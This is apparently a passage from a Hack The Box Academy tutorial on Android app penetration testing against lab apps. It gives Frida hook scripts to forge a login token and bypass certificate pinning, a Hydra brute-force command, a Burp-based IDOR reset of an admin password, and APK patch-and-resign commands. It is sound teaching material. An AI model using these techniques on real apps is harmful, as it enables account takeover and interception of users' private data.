On the front page, a banner advertising a new app version is show.  The credentials `test/test` are also provided, allowing users to experiment with the app's functionality. Go ahead and onfigure the remote server's IP and port by tapping the `Configure IP Address` link at the bottom left of the screen.

![MyBank app screen with fields for IP address and port, cancel and OK buttons, login button, and 'Stay logged in' checkbox.](images/module-249-089.png)

Once configured, we will use the credentials `test/test` to log in to the application.

![MyBank app screen showing total balance $11,111, options to transfer money, view transactions, banking services, and recent activity list.](images/module-249-088.png)

After logging in, we are met with an overview of the user's bank account. On the login screen, we also notice the checkbox `Stay logged in`. Checking this box allows us to log in app automatically, without entering the credentials on the login screen. Let's use JADX to read the source code of the application.

```shell
jadx-gui myapp.apk
```

Reading the `AndroidManifest.xml` file, we see the`StayLoggedIn` class extending the `Application` class.

```xml
android:name="com.hackthebox.myapp.StayLoggedIn"
```

Like we discussed previously, a class that extends `Application` is executed when the app starts, before any other Activity runs. Now, let's inspect the code found within the `StayLoggedIn` class.

![File explorer showing AndroidManifest.xml with application configuration and activities for Myapp.](images/module-249-095.png)

Starting with the contents of the `onCreate()` method, we observe that if the condition `getAutoLoginState().equals("true")` is met, the method `connectWithHTTPBackend()` is called. Inspecting this method reveals an HTTP POST request sent to the URL `http://192.168.5.13/stayLoggedIn.php`.

![File explorer showing Java code for StayLoggedIn class with onCreate and connectWithHTTPBackend methods handling login state and HTTP connection.](images/module-249-094.png)

Notice that the variable `str` stores a return value from `URLEncoder.encode(this.stayLoggedInToken, "UTF-8");` Referring back to the `onCreate()` method, we also find that `this.stayLoggedInToken` holds the return value from `createToken(getUsername(), this);`. It appears the application generates a token using the encrypted username, then passes it as a parameter within a POST request un order to enable the stay-logged-in feature. Double-clicking the `getUsername()` method takes us to the following snippet.

![File explorer showing Java code for StayLoggedIn class with getUsername method retrieving and decrypting user data.](images/module-249-093.png)

Here, we find evidence that the username is fetched from the application's local database. Double-clicking the method `createToken()` lets us dig deeper.

![File explorer showing Java code for StayLoggedIn class with methods for createToken, generateKey, getAutoLoginState, and putToken.](images/module-249-092.png)

The methods `createToken()` and `generateKey()` shown above indicate that the username is encrypted using the AES algorithm with the key `s8Zr3Ghj9q2Bv1Xp`. The resulting encrypted string is then stored in Shared Preferences by calling the method `putToken(encodeToString, context)`.  To verify that the variable `stayLoggedInToken` indeed contains the encrypted username, we’ll attempt to decrypt its value. First, we need to hook into the app and extract the token using Frida. Let’s create a file named `get_token.js` and include the following JavaScript code.

```js
Java.perform(function () {
    var StayLoggedIn = Java.use("com.hackthebox.myapp.StayLoggedIn");

    StayLoggedIn.putToken.overload('java.lang.String', 'android.content.Context').implementation = function (token, context) {
        
	  console.log("Token: " + token");

        return this.putToken(token, context);
    };
});

```

We learned the app's package name (`com.hackthebox.myapp`) while examining the `AndroidManifest.xml` file during our earlier enumeration. Now, let's issue the following command to start the Frida server and hook the token value.

```shell
adb shell /data/local/tmp/frida-server &
frida -U -l get_token.js -f com.hackthebox.myapp

     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.hackthebox.myapp`. Resuming main thread!                   
[Android Emulator::com.hackthebox.myapp ]-> Token: /bUPORtfAdrYQ1os826nhA==
```

Our script is successful, and the value `/bUPORtfAdrYQ1os826nhA==` is printed to the terminal. Using [CyberChef](https://gchq.github.io/CyberChef/) and the previously discovered key `s8Zr3Ghj9q2Bv1Xp`, we can then decrypt it.

![Decryption tool interface with AES decryption settings, input field containing encoded text, and output showing 'test'.](images/module-249-097.png)

The decrypted text turns out to be "`test`", confirming that the app's stay-logged-in feature encrypts the username and uses it as an authentication token. This also implies that if we obtain another user's username, we could craft a valid authentication token and log in as that user. 

Examining the `LoginActivity` code reveals that the app makes an HTTP request to the `login.php` page on the remote server, posting the `username` and `password` to authenticate.
 

![File explorer showing Java code for LoginActivity with connectWithHTTPBackend method handling HTTP connection and login data submission.](images/module-249-096.png)

Using Curl, let's issue an HTTP request and POST the incorrect credentials `user/user` to the `login.php` page.

```shell
curl -X POST -d "username=user&password=user"  http://192.168.5.13/login.php
 
Wrong username.
```

The message `Wrong username` indicates that the `username` parameter is specifically incorrect. This suggests that we can attempt to brute-force the `username` value. To do this, we can use [Hydra](https://github.com/vanhauser-thc/thc-hydra) along with a wordlist such as [rockyou](https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt).

```shell
hydra -L /usr/share/wordlists/rockyou.txt -p test 192.168.5.13 http-post-form '/login.php:anchor=^^&username=^USER^&password=^PASS^:F=Wrong username.' -v 

<SNIP>
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2024-02-21 13:18:17
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:14344399/p:1), ~896525 tries per task
[DATA] attacking http-post-form://192.168.5.13:80/login.php:anchor=^^&username=^USER^&password=^PASS^:F=Wrong username.
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[80][http-post-form] host: 192.168.5.13   login: maria   password: test
```

The brute-force attempt is successful, and the username `maria` is discovered. Next, we need to encrypt this username and use it as a token to log in to the app. Using the encryption key `s8Zr3Ghj9q2Bv1Xp` in [CyberChef](https://gchq.github.io/CyberChef/) with the appropriate configuration returns the Base64-encoded encrypted string `HvjC9ylN6MwigL/l2HiFtw==`.

![Encryption tool interface with AES encryption settings, input field containing 'maria', and output showing Base64 encoded text.](images/module-249-101.png)

Directly inserting the encrypted string `HvjC9ylN6MwigL/l2HiFtw==` into Shared Preferences will not work, as the code shows the token is retrieved from the database. Instead, we can use a Frida script to modify the `stayLoggedInToken` value at runtime.

According to the line `String str = "stayLoggedInToken=" + URLEncoder.encode(this.stayLoggedInToken, "UTF-8");` in the `StayLoggedIn` activity, the value ultimately stored in `stayLoggedInToken` is the result of calling `URLEncoder.encode()`. To write our Frida script, we first need to understand how this method works. A quick search for `android urlencoder` leads to the following result:

![Google search for 'android urlencoder' showing top result from Android Developers site.](images/module-249-100.png)

The documentation shows that the `URLEncoder` class belongs to the `java.net` package, which is required for our script.

![Android Developers URLDecoder class reference page, showing class hierarchy and methods list.](images/module-249-099.png)

It also reveals that there are three overloaded `encode()` methods, each accepting different argument types.

![Summary of public methods for URL encoding, showing three encode methods with parameters and descriptions.](images/module-249-098.png)

This information is essential to making the correct hook in our Frida script. Before proceeding, let’s manually URL-encode the token using the following commands:

```shell
apt install gridsite-clients
urlencode "HvjC9ylN6MwigL/l2HiFtw=="

HvjC9ylN6MwigL%2Fl2HiFtw%3D%3D
```

Now, create a file named `put_token.js` and add the following JavaScript code.

```js
Java.perform(function () {

 // Use Java.use to get a reference to the java.net.URLEncoder class. 
 var myClass = Java.use("java.net.URLEncoder");

     	// Hook the overload of the encode method that takes two String parameters.
 	myClass.encode.overload('java.lang.String', 'java.lang.String').implementation = function(a, b) {
   
  	// Log a message indicating that we're inside the hooked method.
        console.log("In The Activity");

        // Call the original encode method with its original arguments.
        var retValue = this.encode(a, b);
      
	// Log the original return value of the encode method.
        console.log("\nToken: ", retValue);

        // Specify the new return value we want to use instead.
        var newRetValue = "HvjC9ylN6MwigL%2Fl2HiFtw%3D%3D";

        // Log the new return value that we're going to return.
        console.log("\nNew Return Value=", newRetValue);

        // Return the new return value, effectively overriding the method's original return value.
        return newRetValue;
    };
});
```

Once our script is ready, we can run Frida and observe the results.

```shell
frida -U -l post_token.js -f com.hackthebox.myapp 
3s
     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.hackthebox.myapp`. Resuming main thread!                   
[Android Emulator::com.hackthebox.myapp ]-> In The Activity

Original Return Value= %2FbUPORtfAdrYQ1os826nhA%3D%3D%0A

New Return Value= HvjC9ylN6MwigL%2Fl2HiFtw%3D%3D
```

![MyBank app screen showing total balance, options to transfer money, view transactions, banking services, and recent activity list.](images/module-249-102.png)

The injection is successful. The token for the user `maria` has been correctly injected into the `stayLoggedInToken` variable and sent in the POST request to the remote server.


# Intercepting API Calls

Intercepting API calls in Android applications allows you to uncover how an app nteracts with remote servers and external resources. By mastering this technique, you will gain deep insights into the inner workings of applications, including how they send and receive data and, more importantly, how they handle sensitive information. Intercepting API calls not only helps us understand the communication between an app and its server but also a gateway to discovering potential vulnerabilities that could be exploited. These vulnerabilities—covered extensively in our [API Attacks](https://academy.hackthebox.com/module/details/268) module—can include insecure data transmission, exposure of sensitive information, and flaws in authentication.

In the following example, we will use [Burp Suite](https://portswigger.net/burp) to intercept the network traffic of an Android application that communicates with a remote server. Burp is a tool that can be used for testing any web-based application communicating with a server, including Android apps. One of its features is including a proxy server, which we will utilize during this demonstration. In this example, we will primarily use an Android Virtual Device (AVD), though the process is compatible with any other Android device, physical or emulated. Let's connect to the device via ADB and install the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Running the application, we can see that it provides the user with three options: `Discover Music`, `Subscribe`, and `Promotion Code`.

![Musick app screen with options to discover music, subscribe, and enter promotion code.](images/module-249-105.png)

The first option displays a list of songs the user can navigate. The second option allows the user to make a new subscription, while the third allows the user to claim a promotion code. Before claiming a code, let's configure the IP address by tapping the `Configure IP Address` link on the bottom left.

![Musick app screen with IP address and port input fields, and options to discover music and subscribe.](images/module-249-104.png)

Once this is set, tap the `Promotion Code` button and the `Get Promotion Code`.

![Musick app screen with promotion code offer, button to get code, and displayed basic subscription code.](images/module-249-103.png)

The code `e4d909c290d0fb1ca068ffaddf22cbd0` is displayed on the screen, indicating it's for the `Basic` subscription. This code can be used on the `Subscribe` screen to activate the `Basic` tier. Let's examine the app's source code using JADX to see whether other subscription levels are also accessible (or properly secured).

```shell
jadx-gui myapp.apk
```

![Code editor showing a project structure with PromotionActivity class and JSON parsing method for handling promotion codes.](images/module-249-106.png)

Inside the `onCreate()` method of the `PromotionActivity` class, we find that the method `jsonParse008()` is invoked. This function initiates a network request to retrieve promotion codes from a JSON file hosted on a remote server, which are then displayed in the app’s UI. Within this method, there's a notable line:

```java
JsonObjectRequest(0, getIntent().getStringExtra("url") + "/" + h45s23(), null, ....
```

Here, the app appends the return value of `h45s23()` to a base URL that was passed via an `Intent` extra. This most likely references a specific JSON file containing data about available subscription types. The obfuscated function name, rather than a plain path, suggests the developer intended to hide or obscure the endpoint. Searching for `JsonObjectRequest` confirms it's part of the [Volley library](https://google.github.io/volley/), commonly used for HTTP networking.

![Google search for 'JsonObjectRequest' showing top result from Javadoc.io about Volley API.](images/module-249-108.png)

According to the documentation, the request uses the HTTP protocol.

![Constructor details for JsonObjectRequest, showing parameters: method, URL, jsonRequest, listener, and errorListener.](images/module-249-107.png)

This means we can intercept and inspect the request using a tool like Burp Suite. However, to use Burp Suite with our Android Virtual Device, we first need to set up the environment. Start by identifying the IP address of your host machine, as this is where the proxy server will run.

```shell
ifconfig

<SNIP>
en11: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	options=400<CHANNEL_IO>
	ether b6:30:9f:19:84:2c
	inet 10.11.3.2 netmask 0xfffffc00 broadcast 10.11.3.255
	nd6 options=201<PERFORMNUD,DAD>
	media: autoselect
	status: active
```

In this example, the host IP is `10.11.3.2`, found on the `en11` interface—though yours may differ (e.g., `eth0`, `tun0`). Next, download [Burp Suite Community Edition](https://portswigger.net/burp/communitydownload) and configure a proxy listener. Open Burp, navigate to `Proxy` → `Proxy Settings`, then under `Proxy Listeners`, select the current entry (`127.0.0.1:8080`) and click `Edit`. In the pop-up window, set the bind address to `Specific address` and enter the IP `10.11.3.2`.

![Edit proxy listener settings in Burp, showing port 8080 and specific address 10.11.3.2 selected.](images/module-249-114.png)

Now configure your Android Virtual Device. Go to `Settings` → `Internet` → `Android Wi-Fi`, tap the pencil icon, expand `Advanced options`, and under `Proxy`, choose `Manual`. Enter the host IP and port (e.g., `10.11.3.2:8080`).

![Android WiFi settings with manual proxy configuration, hostname 10.11.3.2, port 8080, and bypass list.](images/module-249-113.png)

After configuring the proxy on both the host and the emulator, ensure that the `Intercept is on` button is toggled on inside Burp Suite.

![Burp Suite interface showing Proxy tab with Intercept on, and options for HTTP history, WebSockets history, and proxy settings.](images/module-249-112.png)

Next, open the app, configure the IP and port using the in-app `Configure IP Address` option (bottom-left corner), then navigate to the `Promotion Code` screen and tap `Get Promotion Code` to send the request. Check the Burp proxy to view the captured request:

![Burp Suite Proxy tab showing intercepted HTTP GET request to 10.11.3.2:8000 with headers.](images/module-249-111.png)

Looking at the intercepted request, we see the app trying to fetch a JSON file from a remote server. Open the URL `http://10.11.3.2:8000/subscriptionTypesForMusick.json` in your browser.

![JSON data showing promo codes for subscription types: Basic, Premium, with details on duration and price.](images/module-249-110.png)

Before pasting the code into the app’s `Subscribe` screen, ensure interception is disabled by clicking the `Intercept is on` button in Burp Suite so that it switches to `Intercept is off`. This prevents the proxy from blocking the request. Now, paste the code into the `Premium+` field and submit.

![Musick app subscription screen with options for Basic, Premium, and Premium+; success message for Premium+ subscription.](images/module-249-109.png)

The process is successful, and the message `Successfully subscribed to Premium+ Subscription` is displayed in the app.


# IDOR Attack

`Insecure Direct Object Reference (IDOR)` vulnerabilities occur when an application exposes direct access to server-side objects, based on user input. In this context, an "object" refers to any internal resource the web server manages—such as user records, files, database entries, or other identifiers tied to specific user actions. When these objects are referenced using predictable or modifiable values (e.g., user IDs or file names), attackers can manipulate input parameters to access or modify data that does not belong to them. For example, a URL like `/account?id=1001` may retrieve the account details for a specific user. If the application fails to verify the requesters level of authorization, they could then increment or change the ID (e.g., `/account?id=1002`) to access someone else's data—resulting in a classic IDOR vulnerability.

In this example, we will examine a password manager application to demonstrate how an attacker could exploit an IDOR vulnerability to access another user’s sensitive data or perform unauthorized actions on their behalf. Similar to the previous section, we will use Burp Suite to intercept the application's network traffic with the remote server. This time, however, our goal is to tamper with the data exchanged between the app and server in order to uncover and exploit IDOR issues.

We will use an Android Virtual Device (AVD) for this exercise, although the process is compatible with any Android device, whether physical or emulated. Let's begin by connecting to the device via ADB and installing the application.


```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Upon launching the app, we are prompted to enter the remote server's IP and Port.

![Screen with fields to enter IP address and port, and a 'Connect' button.](images/module-249-118.png)

Once the IP and port are configured, a login screen is presented.

![Login screen with fields for username and password, and buttons for login and register.](images/module-249-117.png)

Currently, we do not have an account registed registered. Create a new one by tapping the `Register` link below the `LOGIN` button, and set the username and password as `test:test`.

![Registration screen with fields for username and password, and a 'Register' button.](images/module-249-116.png)

After tapping `REGISTER`, the user dashboard is displayed—along with a field for editing our password.

![User management screen with fields for ID, username, password, role, and an 'Update' button; success message displayed.](images/module-249-115.png)

Let's use JADX to analyze the application's source code and understand how it handles user data when communicating with the remote server.

```bash
jadx-gui myapp.apk
```

![Code editor showing project structure with EditActivity class and update method for HTTP POST request handling.](images/module-249-122.png)

Within the `EditActivity` class, the `update(`) method shows that the app sends a POST request to `manage.php` with the parameters `"username"` and `"password"`. This suggests that the backend uses the `username` parameter to identify the account being updated. If true, this behavior introduces a serious IDOR vulnerability, as an attacker may be able change another user’s password. By modifying the username field in the request, an malicious actor might reset the password for any existing user—without needing to authenticate.

To test this, we'll configure Burp Suite as a proxy to intercept the app's POST request and attempt to modify the username parameter. Setting this up involves the same steps outlined in the previous section: configuring Burp with the host machine's IP and port, updating the AVD's proxy settings, and enabling interception in Burp. Once the proxy is in place, tap the `UPDATE` button in the app. Return to Burp Suite, and you should see the captured POST request.

![Burp Suite Proxy tab showing intercepted HTTP POST request to 192.168.5.9:8000 with headers and form data for username and password.](images/module-249-121.png)

The request parameters appear as `username=test&password=test`. While one approach is to brute-force common usernames to discover valid accounts, we can start by testing the username `admin`. Modify the form data of the POST request to `username=admin&password=test`. If an admin user exists, this would reset their password to `test`. The modified request should look like this:

![Burp Suite Proxy tab showing intercepted HTTP POST request to 192.168.5.9:8000 with headers and form data for admin username and password.](images/module-249-120.png)

Now, click on `Forward` to send the edited request. Back in the application, we are redirected to the login screen. Login using the credentials `admin/test`.

![Manager screen with fields for ID, username, password, role, and an 'Update' button.](images/module-249-119.png)

The attack is successful. We've gained access to the `admin` account and now have full ability to view and modify its data.


# SSL/TLS Certificate Pinning Bypass

`SSL/TLS certificate pinning` is a common technique used by developers to enhance the security of mobile applications.It ensures that the app communicates only with a specific, trusted server by verifying the server’s certificate against a known copy embedded in the app. However, if improperly implemented or combined with other vulnerabilities, this security feature may create a false sense of protection. Understanding how to bypass SSL pinning is essential for penetration testers evaluating the security of an application’s network communication.

[SSL (Secure Sockets Layer)](https://www.cloudflare.com/learning/ssl/what-is-ssl/) pinning—more accurately referred to as `TLS (Transport Layer Security)` pinning, as SSL is now deprecated—is a security measure designed to prevent man-in-the-middle (MITM) attacks. It involves `pinning` or hardcoding the certificate or public key of a known, trusted server into an application. This way, the app can verify the identity of the server it's connecting to, ensuring that the data is being sent to and received by the correct entity.

When an app communicates over HTTPS, it relies on a chain of trust established through [Certificate Authorities (CAs)](https://www.digicert.com/blog/what-is-a-certificate-authority). A CA is an entity that issues digital certificates, which are used verify the identity of participants in secure communications over the Internet. The CA issues certificates to entities after verifying their identity, and the app trusts the certificate if it is signed by a known CA. However, this trust model is not foolproof. If a CA is compromised or impersonated, an attacker might intercept and alter communications. Certificate pinning strengthens this trust model by having the app carry a predefined copy of the server's certificate or public key. When the app makes a network request, it compares the received server's certificate (or public key) with the one it has pinned. If they match, the app can trust the server. If not, the app can assume a potential MITM attack and abort the connection. Certificate pinning can be done by hardcoding the entire digital public certificate or only the public key (or a hash of the public key) of the server in the app. Both are considered effective methods to enhance the security of an application and prevent man-in-the-middle (MITM) attacks.

Despite its advantages, SSL/TLS pinning can still be bypassed using dynamic instrumentation tools like Frida. These allow attackers to modify the app's behavior at runtime, including bypassing security checks. In this example, we'll demonstrate how to bypass certificate pinning using an Android Virtual Device (AVD), although the method applies equally to physical devices. Begin by connecting to the AVD via ADB and installing the application:

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

## Device Setup

Before launching the app, configure the hosts file on the AVD to resolve the target domain to the appropriate IP address. First, boot the AVD in writable mode. Assuming you’ve created a rooted AVD named `Pixel_3a_API_34` and that Android SDK is installed in your home directory, run the following:

```shell
~/Android/sdk/emulator/emulator -avd Pixel_3a_API_34 -netdelay none -netspeed full -dns-server 8.8.8.8 -writable-system

INFO    | Android emulator version 33.1.23.0 (build_id 11150993) (CL:N/A)
INFO    | Found systemPath /Users/bertolis/Library/Android/sdk/system-images/android-34/google_apis/arm64-v8a/
INFO    | Storing crashdata in: , detection is enabled for process: 14952
INFO    | Duplicate loglines will be removed, if you wish to see each individual line launch with the -log-nofilter flag.
INFO    | Changing default hw.initialOrientation to portrait
INFO    | Increasing RAM size to 2048MB
WARNING | System image is writable
<SNIP>
```

Once the device has started, issue the following commands. Replace the IP address `192.168.5.183` with that of the remote server.

```shell
adb root
adb remount
adb shell mount -o rw,remount /system
adb shell 'echo "192.168.5.183   www.chatapp.com" >> /system/etc/hosts'
adb shell mount -o ro,remount /system
adb shell reboot
```

This will remount the `/system` partition in writable mode, allowing us to edit files located within it. After editing the `hosts` file, the process remounts the partition in read-only mode and reboots the device. Once the domain has been added to the hosts file, any requests from the app to this domain will be redirected to the IP address 192.168.1.183. After the device restarts, we can run the application. Replace with the server's `PORT` while using the app if necessary.

## Bypassing SSL Pinning

Running the application, we see that it's an app designed for chatting and sending encrypted messages.

![ChatApp screen with end-to-end encryption message, under construction notice, and input field with 'Send' button.](images/module-249-123.png)

Let's examine the application's source code using JADX, and find out if the communication with the remote server is secure.

```shell
jadx-gui myapp.apk
```

![Code editor showing project structure with MainActivity class and sendMessage method for handling message sending.](images/module-249-124.png)

The `sendMessage()` method saves encrypted messages by calling `saveMessageToDatabase()`. It also invokes the method:

```java
MainActivity.this.m126lambda$sendMessage$1$comhacktheboxchatappMainActivity(obj);
```

This in turn calls `sendToServer()`, whose return value is the message written to the database.

![Code editor showing MainActivity class with sendToServer method for sending messages via HTTP request.](images/module-249-125.png)

The snippet above sends a POST request to `https://www.chatapp.com:8000/message` and includes the user's input, `str`, as a parameter. Notably, it also implements certificate pinning via the line:

```java
CertificatePinner.Builder().add("www.chatapp.com", certHash());
```

Searching for `CertificatePinner` leads to documentation for the `okhttp3` library:

![Google search for 'CertificatePinner' showing top result from Square Open Source about OkHttp API.](images/module-249-130.png)

Here, we find that `CertificatePinner` exists as a class within the `okhttp3` package.

![CertificatePinner class documentation from OkHttp3, explaining certificate pinning and setup example with code snippet.](images/module-249-129.png)

According to the documentation, `CertificatePinner` pins a certificate's Subject Public Key Info using either base64 SHA-256 (commonly used in HTTP Public Key Pinning) or SHA-1 hashes. The usage pattern `.add(hostname, "sha256/...")` matches the one found in the application. Based on this, the pinned host is `www.chatapp.com`, and the certificate hash is returned from the method `certHash()`. This confirms the app uses both HTTPS and certificate pinning to secure communication. Let's try to intercept this request using Burp Suite. Follow the same proxy setup steps outlined in the previous `Intercepting API Calls` section. Then, send a message (e.g., `hello`) from the app. 

Although the request was issued, Burp's Intercept tab shows nothing. However, the Event Log shows activity:

![Event log showing an error from Proxy: TLS connection to www.chatapp.com:8000 failed due to certificate_unknown.](images/module-249-128.png)

The alert indicates that the client does not trust or recognize the server's TLS certificate. We can resolve this issue by creating a CA certificate in Burp, installing it on the device, and configuring the application to trust this custom certificate. In Burp, we navigate to `Proxy` -> `Proxy Settings`, and under the `Proxy listeners` section, we click on `Regenerate CA certificate` and click `Yes` to the pop-up window.

![Proxy listeners settings in Burp showing a running listener on 10.11.3.2:8080 with options to edit, remove, and manage CA certificates.](images/module-249-127.png)

Next, click on `Import/export CA certificate`, select `Certificate in DER format` under the `Export` section, and follow the steps to save the file.

![CA Certificate export/import options in Burp, with selections for DER format and PKCS#12 keystore, and buttons for cancel and next.](images/module-249-126.png)

In this example, we will save the file on the Desktop using the name `BurpCA.cer`. Then, we can exit the `Settings` window and upload and install the exported file on the device. We can upload the file using ADB.

```shell
adb push ~/Desktop/BurpCA.cer /sdcard/Download/

/Users/bertolis/Desktop/BurpCA.cer: 1 file pushed, 0 skipped. 0.3 MB/s (939 bytes in 0.003s)
```

Now, we can install the certificate by navigating to `Settings` -> `Security and privacy` -> `More security & privacy` -> `Encryption & credentials` -> `Install a certificate` -> `CA certificate` -> `INSTALL ANYWAY`, and tap the file `BurpCA.cer`. The message `CA certificate installed` should be displayed on the screen.

![Install a certificate screen with options for CA, VPN & app user, and Wi-Fi certificates; CA certificate installed message.](images/module-249-131.png)

From here, we can inspect the app's network configuration using APKTool:

```shell
apktool d ChatApp.apk
ls -l ChatApp/res/xml/

total 24
-rw-r--r--  1 bertolis  bertolis   62 Mar  7 21:05 backup_rules.xml
-rw-r--r--  1 bertolis  bertolis  108 Mar  7 21:05 data_extraction_rules.xml
-rw-r--r--  1 bertolis  bertolis  304 Mar  7 21:05 network_security_config.xml
```

This reveals the file `network_security_config.xml`, which contains the network security configurations of the app. Therefore, it can be used to specify custom trusted Certificate Authorities (CA). 

```shell
cat ChatApp/res/xml/network_security_config.xml

<?xml version="1.0" encoding="utf-8"?>
<network-security-config>
    <base-config cleartextTrafficPermitted="true">
        <trust-anchors>
            <certificates src="system" />
            <certificates src="@raw/certificate" />
        </trust-anchors>
    </base-config>
</network-security-config>% 
```

The line `<certificates src="@raw/certificate" />` indicates that the app stores and trusts a certificate located in `./raw/certificate`. Listing this directory shows the following results.

```shell
ls -l ChatApp/res/raw

-rw-r--r--  1 bertolis  bertolis  955 Mar  7 21:05 certificate.der
```

Let's patch the application and replace this certificate with the one we exported from Burp.

```shell
cp BurpCA.cer ChatApp/res/raw/certificate.der
```

Next, we re-build and sign the app using the following commands.

```shell
apktool b ChatApp
echo -e "password\npassword\njohn doe\ntest\ntest\ntest\ntest\ntest\nyes" > params.txt
cat params.txt | keytool -genkey -keystore key.keystore -validity 1000 -keyalg RSA -alias john
zipalign -p -f -v 4 ChatApp/dist/ChatApp.apk myChatApp.apk
echo password | apksigner sign --ks key.keystore myChatApp.apk

Keystore password for signer #1:
```

Uninstall `ChatApp` and install the patched `myChatApp`. We already know the app's package name from our earlier analysis with JADX.

```shell
adb uninstall com.hackthebox.chatapp
adb install myChatApp.apk

Performing Incremental Install
Serving...
All files should be loaded. Notifying the device.
Success
Install command complete in 125 ms
```

After replacing the trusted `certificate.der` file in `network_security_config.xml` with the one exported from Burp, sending a message and intercepting it with Burp no longer triggers any alert messages or errors. This indicates that the application now trusts the Burp certificate. However, to fully intercept the requests in plaintext, we also need to address certificate pinning. The app likely uses a hardcoded SHA256 hash of the server's p public key, and it may still block the connection if the received certificate doesn't match this value. To bypass this, we must replace the hardcoded hash with the SHA256 hash of the Burp certificate.

As a first step, we'll use Frida to hook the return value of the `certHash()` method and confirm that it returns the expected SHA256 value. Let's create a file named `snippet.js` and add the following content:

```js
// Wait for 5 seconds before executing the function to ensure the Java environment is fully loaded.
setTimeout(function() {
    // Perform operations within the Java VM
    Java.perform(function () {
        // Reference the MainActivity class of the target application
        var MainActivity = Java.use("com.hackthebox.chatapp.MainActivity");
        
        // Check if the certHash method exists in MainActivity
        if (MainActivity.certHash) {
            // Override the implementation of certHash method
            MainActivity.certHash.implementation = function () {
                // Call the original certHash method and store its return value
                var returnValue = this.certHash();
                // Log the original return value of certHash() method
                console.log("\ncertHash() return value: " + returnValue);

                // Return the original certificate hash value without making any changes
                return returnValue;
            };
            // Log a message indicating successful hooking of the certHash method
            console.log("certHash method hooked successfully.");
        } else {
            // Log a message if the certHash method cannot be found in MainActivity
            console.log("certHash method not found.");
        }
    });
// Set a delay of 5000 milliseconds (5 seconds) before executing the above script
}, 5000);
```

Then, we execute the following command to run the script, and once the app is started, we tap the `SEND` button.

```shell
frida -U -l snippet.js -f com.hackthebox.chatapp                                             14s ≡
     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator 5554 (id=emulator-5554)
Spawned `com.hackthebox.chatapp`. Resuming main thread!                 
[Android Emulator 5554::com.hackthebox.chatapp ]-> certHash method hooked successfully.

certHash() return value: sha256/dsWDLWseOwJ5FOuYjjooIdLtY49WuQAYWE4V9ZkuhHE=
```

The return value confirms  that it's the SHA256 hash of the public key. Let's change the return value to the SHA256 hash of the Burpsuite certificate. First, we have to extract it by issuing the following command.

```shell
openssl x509 -in BurpCA.cer -pubkey -noout | openssl rsa -pubin -outform der | openssl dgst -sha256 -binary | openssl enc -base64

writing RSA key
oIRt9h6JBHnXEXpbd3R/SocR4j4Clv2+lyZXssKOFTA=
```

Next, update the script to look like this:
```js
// Wait for 5 seconds before executing the function to ensure the Java environment is fully loaded.
setTimeout(function() {
    // Perform operations within the Java VM
    Java.perform(function () {
        // Reference the MainActivity class of the target application
        var MainActivity = Java.use("com.hackthebox.chatapp.MainActivity");
        
        // Check if the certHash method exists in MainActivity
        if (MainActivity.certHash) {
            // Override the implementation of certHash method
            MainActivity.certHash.implementation = function () {
                // Call the original certHash method and store its return value
                var returnValue = this.certHash();
                // Define a new certificate hash value
                var newCertHash = "sha256/oIRt9h6JBHnXEXpbd3R/SocR4j4Clv2+lyZXssKOFTA=";

                // Log the original return value of certHash() method
                console.log("\ncertHash() return value: " + returnValue);
                // Log the new certificate hash value you wish to use
                console.log("certHash() new value: " + newCertHash);

                // Return the original certificate hash value without making any changes
                return newCertHash;
            };
            // Log a message indicating successful hooking of the certHash method
            console.log("certHash method hooked successfully.");
        } else {
            // Log a message if the certHash method cannot be found in MainActivity
            console.log("certHash method not found.");
        }
    });
// Set a delay of 5000 milliseconds (5 seconds) before executing the above script
}, 5000);
```

This time, the SHA256 hash `oIRt9h6JBHnXEXpbd3R/SocR4j4Clv2+lyZXssKOFTA=` will be returned to the application, overriding the original pinned hash. This forces the app to trust the Burp certificate, allowing the request to be intercepted in plaintext. Run the following command to execute the script:

```shell
frida -U -l snippet.js -f com.hackthebox.chatapp

<SNIP>
   . . . .   Connected to Android Emulator 5554 (id=emulator-5554)
Spawned `com.hackthebox.chatapp`. Resuming main thread!                 
[Android Emulator 5554::com.hackthebox.chatapp ]-> certHash method hooked successfully.

certHash() return value: sha256/dsWDLWseOwJ5FOuYjjooIdLtY49WuQAYWE4V9ZkuhHE=
certHash() new value: sha256/oIRt9h6JBHnXEXpbd3R/SocR4j4Clv2+lyZXssKOFTA=
```

![Burp Suite Proxy tab showing intercepted HTTP POST request to www.chatapp.com:8000 with message content; options to send to Repeater.](images/module-249-132.png)

Just as we anticipated, the parameter `message=hello` is intercepted successfully. Let's now click on three rows on the right of the window and select `Send to Repeater` to then intercept the response of the request. To accomplish this, we first need to configure our host machine's `/etc/hosts` file to map the domain name `www.chatapp.com` to the server's IP address.

```shell
echo "192.168.1.183   www.chatapp.com" | sudo tee -a /etc/hosts > /dev/null
```

Finally, we navigate to `Repeater` from the top menu bar and click on `Send`.

![Burp Suite Repeater tab showing HTTP POST request to www.chatapp.com:8000 with message 'hello' and JSON response with welcome message.](images/module-249-133.png)

We have effectively bypasses the certificate pinning, as the parameter `hiddenParam` is ultimately revealed.


# Skills Assessment
---

